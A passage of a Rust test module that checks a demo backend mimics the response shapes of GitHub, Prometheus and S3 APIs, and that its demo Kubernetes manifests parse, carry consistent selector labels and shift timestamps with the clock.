            ("GET /installation/repositories", "/repositories"),
            ("GET /repos/acme/web/contents", "/folder"),
            ("GET /repos/acme/web/contents/Dockerfile", "/file"),
        ] {
            let demo = serde_json::from_str(&body(address, request, "").await).unwrap();
            assert_plays(&demo, real.pointer(name).unwrap(), request);
        }
    }

    #[test]
    fn the_demo_answers_in_the_shape_of_prometheus() {
        let real: Value =
            serde_json::from_str(include_str!("demo-upstream/prometheus.json")).unwrap();
        let mut state = state();
        DISKS.get_or_init(|| disks(&mut state.objects));
        let web = r#"namespace="shop",pod=~"web-[a-z0-9]{1,10}-[a-z0-9]{5}""#;
        let service = r#"namespace="shop",service=~"web""#;
        for (kind, promql) in [
            (
                "matrix",
                format!("container_memory_working_set_bytes{{{web}}}"),
            ),
            ("matrix", format!("service_requests{{{service}}}")),
            ("matrix", r#"probe_success{namespace="shop"}"#.to_owned()),
            (
                "vector",
                format!("service_request_duration_seconds_bucket{{{service}}}"),
            ),
            (
                "vector",
                format!("timestamp(service_requests_counted{{{service}}})"),
            ),
            ("vector", r#"probe_success{namespace="shop"}"#.to_owned()),
            ("vector", "node_filesystem_size_bytes".to_owned()),
        ] {
            let mut query = form_urlencoded::Serializer::new(String::new());
            query.append_pair("query", &promql);
            let route = if kind == "matrix" {
                query
                    .append_pair("start", "1435781430")
                    .append_pair("end", "1435785030")
                    .append_pair("step", "60");
                "/api/v1/query_range"
            } else {
                query.append_pair("time", "1435785030");
                "/api/v1/query"
            };
            let demo = store(&format!("{route}?{}", query.finish())).unwrap();
            assert_eq!(demo["data"]["resultType"], kind, "{promql}");
            assert_ne!(demo["data"]["result"], json!([]), "{promql}");
            assert_plays(&demo, &real[kind], &promql);
        }
    }

    /// The path of each element in `xml`.
    fn elements(xml: &str) -> BTreeSet<String> {
        use xmlparser::{ElementEnd, Token, Tokenizer};
        let mut open: Vec<&str> = Vec::new();
        let mut paths = BTreeSet::new();
        for token in Tokenizer::from(xml) {
            let token = token.unwrap();
            if let Token::ElementStart { local, .. } = token {
                open.push(local.as_str());
                paths.insert(open.join("/"));
            } else if let Token::ElementEnd { end, .. } = token
                && end != ElementEnd::Open
            {
                open.pop();
            }
        }
        paths
    }

    #[tokio::test]
    async fn the_demo_answers_in_the_shape_of_s3() {
        let real = elements(include_str!("demo-upstream/s3.xml"));
        let address = fake_s3().await.unwrap().to_string();
        let list = "GET /uploads/?list-type=2&delimiter=%2F&max-keys=1";
        let delete = "<Delete><Object><Key>robots.txt</Key></Object></Delete>";
        for (request, content, first) in [
            (list, "", "ListBucketResult"),
            ("GET /uploads/?list-type=2", "", "ListBucketResult"),
            ("POST /uploads/?delete", delete, "DeleteResult"),
        ] {
            let demo = elements(&body(&address, request, content).await);
            assert!(demo.contains(first), "{request}: {demo:?}");
            for path in demo {
                assert!(
                    real.contains(&format!("Answers/{path}")),
                    "{request}: {path} is made up"
                );
            }
        }
        assert_eq!(body(&address, "PUT /uploads/new.txt", "new").await, "");
    }

    #[test]
    fn manifests_parse_into_kubernetes_types() {
        let data = Scene::parse(&DEMO_DATA, at_noon()).expect("valid demo-data");
        let shop = data
            .objects
            .iter()
            .find(|objects| objects.namespace == "shop")
            .expect("shop's objects");
        assert!(
            shop.deployments
                .iter()
                .any(|d| d.metadata.name.as_deref() == Some("web"))
        );
        assert!(shop.secrets.iter().any(|s| s.key_count > 0));
        assert!(data.nodes.iter().any(|node| node.metadata.name.is_some()));
        assert!(data.events.contains_key("shop"));
        assert!(data.replica_sets.contains_key("shop"));
    }

    /// Releases are read with the selector of their Deployment.
    #[test]
    fn every_replica_set_has_the_labels_its_selector_asks_for() {
        let data = Scene::parse(&DEMO_DATA, at_noon()).expect("valid demo-data");
        let unlabelled: Vec<_> = data
            .objects
            .iter()
            .flat_map(|objects| &objects.deployments)
            .flat_map(|deployment| {
                let namespace = deployment.metadata.namespace.as_ref().expect("a namespace");
                let spec = deployment.spec.as_ref().expect("a spec");
                data.replica_sets
                    .get(namespace)
                    .into_iter()
                    .flatten()
                    .filter(|set| {
                        set.metadata
                            .owner_references
                            .iter()
                            .flatten()
                            .any(|owner| Some(&owner.uid) == deployment.metadata.uid.as_ref())
                    })
                    .filter(|set| {
                        let labels = set.metadata.labels.clone().unwrap_or_default();
                        !zeabur_model::adapters::selector::matches(&spec.selector, &labels)
                    })
            })
            .map(|set| (&set.metadata.namespace, &set.metadata.name))
            .collect();
        assert!(unlabelled.is_empty(), "{unlabelled:?}");
    }

    #[test]
    fn times_follow_the_clock() {
        let load = |now: &str| {
            Scene::parse(&DEMO_DATA, now.parse().expect("a time")).expect("valid demo-data")
        };
        let earlier = load("2026-10-26T12:00:00Z");
        let later = load("2026-10-27T12:00:00Z");
        let created = |data: &Scene| {
            data.nodes
                .iter()
                .find_map(|node| node.metadata.creation_timestamp.clone())
                .expect("a node's creation time")
                .0
        };
        assert_eq!(
            created(&later).duration_since(created(&earlier)),
            SignedDuration::from_hours(24)
        );
        let event_time = |data: &Scene| {
            data.events["shop"]
                .iter()
                .find_map(|event| event.event_time.clone())
                .expect("an event's time")
                .0
        };
        assert_eq!(
            event_time(&later).duration_since(event_time(&earlier)),
            SignedDuration::from_hours(24)
        );
    }
}
